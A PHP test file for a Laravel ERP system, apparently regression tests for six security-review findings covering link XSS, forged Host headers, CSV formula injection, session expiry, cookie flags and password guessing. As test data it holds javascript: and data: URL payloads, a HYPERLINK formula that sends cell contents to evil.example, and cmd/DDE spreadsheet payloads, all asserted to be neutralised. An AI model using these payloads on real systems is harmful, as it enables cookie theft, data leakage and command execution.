<?php

/*
 * Security review 2026-12-17 (docs/security-review-2026-12-17.md): each finding has a test here that failed before
 * its fix — the attack as a request, then what must not happen.
 */

use App\Models\User;
use Illuminate\Database\Eloquent\Model;
use Illuminate\Notifications\DatabaseNotification;
use Illuminate\Support\Arr;
use Modules\Core\Application\Auth\LoginLock;
use Modules\Core\Application\Export\CsvCell;
use Modules\Core\Application\Export\ListCsvExport;
use Modules\Core\Application\Notifications\Notice;
use Modules\Core\Http\Controllers\LoginController;
use Modules\MasterData\Application\Partners\PartnerCsvExport;
use Modules\MasterData\Models\Partner;
use Symfony\Component\HttpFoundation\Request as SymfonyRequest;

afterEach(function () {
    // the trusted host patterns are static in Symfony's Request: never let one test's patterns reach the next
    SymfonyRequest::setTrustedHosts([]);
});

/** Every link (any key ending in `url`) of the administrators' 通知 rows. */
function adminNoticeLinks(User $admin): array
{
    return DatabaseNotification::query()->where('notifiable_id', $admin->id)->get()
        ->flatMap(fn (DatabaseNotification $notice): array => array_values(array_filter(
            Arr::dot((array) $notice->data),
            fn (mixed $value, string $key): bool => is_string($value) && str_ends_with(strtolower($key), 'url'),
            ARRAY_FILTER_USE_BOTH,
        )))
        ->values()->all();
}

// ---- S-01 権限を依頼する: a script link stored as the administrators' 通知 link (CWE-79) ---------------------------------

it('never stores a script or data link as the link of an access request', function (string $url) {
    $admin = User::factory()->superAdmin()->create();
    $host = (string) parse_url((string) config('app.url'), PHP_URL_HOST);

    $this->actingAs(User::factory()->create())
        ->postJson(route('core.access-request'), ['url' => str_replace('{host}', $host, $url)])
        ->assertOk();

    $links = adminNoticeLinks($admin);
    expect($links)->not->toBeEmpty();
    foreach ($links as $link) {
        expect(preg_match('#^https?://#i', $link) === 1 || (str_starts_with($link, '/') && ! str_starts_with($link, '//')))->toBeTrue("unsafe link: {$link}");
    }
})->with([
    'javascript with this host' => 'javascript://{host}/%0aalert(document.cookie)',
    'mixed-case scheme' => 'JaVaScRiPt://{host}/%0Afetch(1)',
    'vbscript' => 'vbscript://{host}/x',
    'data' => 'data://{host}/text/html;base64,PHNjcmlwdD4=',
]);

it('keeps an access request to a page of this system as its link', function () {
    $admin = User::factory()->superAdmin()->create();

    $this->actingAs(User::factory()->create())
        ->postJson(route('core.access-request'), ['url' => url('/erp/orders?view=1')])
        ->assertOk();

    expect(adminNoticeLinks($admin))->toContain(url('/erp/orders?view=1'));
});

it('lets a 通知 link only be a page address (no script, data or control characters)', function (string $url, ?string $kept) {
    expect(Notice::make('test')->url($url)->urlWith(null))->toBe($kept);
})->with([
    ['javascript:alert(1)', null],
    ["java\tscript:alert(1)", null],
    [' javascript:alert(1)', null],
    ['data:text/html,<script>alert(1)</script>', null],
    ['//evil.example/x', null],
    ['/\\evil.example/x', null],
    ["/erp\n/x", null],
    ['/erp/orders/5', '/erp/orders/5'],
    ['https://erp.example.co.jp/erp/orders/5', 'https://erp.example.co.jp/erp/orders/5'],
]);

// ---- S-02 forged Host / X-Forwarded-Host: the administrators' unlock link pointing at another site (CWE-644) -------------

it('never builds the unlock link of a locked account from a forged host', function () {
    $user = User::factory()->create(['password' => 'Login-1234']);
    $admin = User::factory()->admin()->create();
    $login = ['login' => strstr($user->email, '@', true), 'password' => 'wrong'];

    foreach (range(1, LoginLock::MAX_FAILURES) as $_) {
        $response = $this->post('http://evil.example/login', $login);
        expect($response->getStatusCode())->toBeGreaterThanOrEqual(400);
    }

    foreach (adminNoticeLinks($admin) as $link) {
        expect($link)->not->toContain('evil.example');
    }
});

it('still answers the deployment health check on the loopback address', function () {
    $this->get('http://127.0.0.1:8080/up')->assertOk();
    $this->get('http://localhost/login')->assertOk();
});

it('still answers on the address of the system', function () {
    $this->get(url('/login'))->assertOk();
});

// ---- S-03 CSV of the lists: cells a spreadsheet runs as formulas (CWE-1236) ---------------------------------------------

it('writes text that a spreadsheet would run as a formula as plain text in the list CSV', function (string $value, string $written) {
    $record = new class extends Model
    {
        protected $guarded = [];
    };
    $record->forceFill(['memo' => $value]);

    expect((new ListCsvExport)->row($record, ['memo']))->toBe([$written])
        ->and(CsvCell::safe($value))->toBe($written);
})->with([
    ['=HYPERLINK("https://evil.example/?"&A1,"詳細")', '\'=HYPERLINK("https://evil.example/?"&A1,"詳細")'],
    ['+cmd|\' /C calc\'!A0', '\'+cmd|\' /C calc\'!A0'],
    ['@SUM(1+1)*cmd|\' /C calc\'!A0', '\'@SUM(1+1)*cmd|\' /C calc\'!A0'],
    ["\t=1+1", "'\t=1+1"],
    ['-1500', '-1500'],
    ['-12.5', '-12.5'],
    ['+81-3-1234-5678', "'+81-3-1234-5678"],
    ['普通の品名', '普通の品名'],
    ['', ''],
]);

it('writes formulas as plain text in the 取引先 CSV too', function () {
    $partner = new Partner;
    $partner->forceFill(['name' => '=HYPERLINK("https://evil.example","会社")', 'notes' => '-12']);

    expect((new PartnerCsvExport)->row($partner, ['name', 'notes']))
        ->toBe(['\'=HYPERLINK("https://evil.example","会社")', '-12']);
});

// ---- S-04 a session that outlives a password change on another device (CWE-613) ---------------------------------------

it('signs out the other sessions of a user whose password changed, also on the pages outside the dashboards', function () {
    $user = grantDashboards(User::factory()->create(['password' => 'Login-1234']), 'erp');
    $this->actingAs($user);

    $this->getJson(route('messaging.unread'))->assertOk();

    // the password is changed elsewhere (another device, or an administrator's パスワード再設定)
    $user->forceFill(['password' => 'Changed-5678'])->save();

    $this->getJson(route('messaging.unread'))->assertUnauthorized();
});

// ---- S-05 session cookie without Secure on an HTTPS deployment that forgot SESSION_SECURE_COOKIE (CWE-614) -----------

it('sends the session cookie only over HTTPS when the system runs on HTTPS, unless set otherwise', function (string $appUrl, ?string $setting, bool $secure) {
    $saved = [$_SERVER['APP_URL'] ?? null, $_ENV['APP_URL'] ?? null, $_SERVER['SESSION_SECURE_COOKIE'] ?? null, $_ENV['SESSION_SECURE_COOKIE'] ?? null, getenv('SESSION_SECURE_COOKIE')];
    $_SERVER['APP_URL'] = $_ENV['APP_URL'] = $appUrl;
    unset($_SERVER['SESSION_SECURE_COOKIE'], $_ENV['SESSION_SECURE_COOKIE']);
    putenv('SESSION_SECURE_COOKIE');
    if ($setting !== null) {
        $_SERVER['SESSION_SECURE_COOKIE'] = $_ENV['SESSION_SECURE_COOKIE'] = $setting;
    }

    try {
        expect((bool) (require base_path('config/session.php'))['secure'])->toBe($secure);
    } finally {
        foreach ([['APP_URL', $saved[0], $saved[1]], ['SESSION_SECURE_COOKIE', $saved[2], $saved[3]]] as [$name, $server, $env]) {
            $server === null ? (function () use ($name) {
                unset($_SERVER[$name]);
            })() : $_SERVER[$name] = $server;
            $env === null ? (function () use ($name) {
                unset($_ENV[$name]);
            })() : $_ENV[$name] = $env;
        }
        if (is_string($saved[4])) {
            putenv('SESSION_SECURE_COOKIE='.$saved[4]);
        }
    }
})->with([
    'https' => ['https://erp.example.co.jp', null, true],
    'http (local development)' => ['http://localhost:8080', null, false],
    'https, explicitly off' => ['https://erp.example.co.jp', 'false', false],
]);

// ---- S-06 スーパー管理者 password guessing spread over many addresses (CWE-307) -------------------------------------------

it('slows down スーパー管理者 password guessing that comes from many addresses', function () {
    $superAdmin = User::factory()->superAdmin()->create(['password' => 'Root-1234']);

    foreach (range(1, LoginController::MAX_ACCOUNT_ATTEMPTS) as $i) {
        $this->withServerVariables(['REMOTE_ADDR' => '10.0.'.intdiv($i, 250).'.'.($i % 250 + 1)])
            ->post('/login/admin', ['email' => $superAdmin->email, 'password' => 'guess-'.$i]);
    }

    // even the right password from yet another address waits now
    $this->withServerVariables(['REMOTE_ADDR' => '192.0.2.77'])
        ->post('/login/admin', ['email' => $superAdmin->email, 'password' => 'Root-1234'])
        ->assertSessionHasErrors('email');
    $this->assertGuest();
});
